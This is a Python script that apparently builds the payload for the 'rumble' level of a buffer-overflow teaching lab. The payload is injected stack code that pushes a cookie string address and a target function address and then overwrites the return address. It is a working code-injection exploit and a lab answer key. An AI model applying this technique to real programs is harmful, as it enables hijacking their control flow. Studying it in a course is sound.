#!/usr/bin/env python3
"""Build the string-argument payload for the rumble level."""

from __future__ import annotations

import argparse
import pathlib
import sys

sys.path.insert(0, str(pathlib.Path(__file__).resolve().parents[1] / "tools"))

from payload_common import (
    DEFAULT_COOKIE,
    NORMAL_BUFFER,
    OFFSET_TO_RETURN,
    RUMBLE,
    fill_to,
    little_endian,
    parse_integer,
    push,
    write_hex,
)


parser = argparse.ArgumentParser()
parser.add_argument("--cookie", type=parse_integer, default=DEFAULT_COOKIE)
parser.add_argument("--buffer-address", type=parse_integer, default=NORMAL_BUFFER)
parser.add_argument("--output", type=pathlib.Path, default=pathlib.Path("build/t04-rumble.hex"))
args = parser.parse_args()

string_offset = 88
string = f"{args.cookie:08X}".encode("ascii") + b"\x00"
code = push(args.buffer_address + string_offset) + push(0) + push(RUMBLE) + b"\xc3"
code = fill_to(code, string_offset)
code += string
payload = fill_to(code, OFFSET_TO_RETURN) + little_endian(args.buffer_address)
write_hex(args.output, payload)
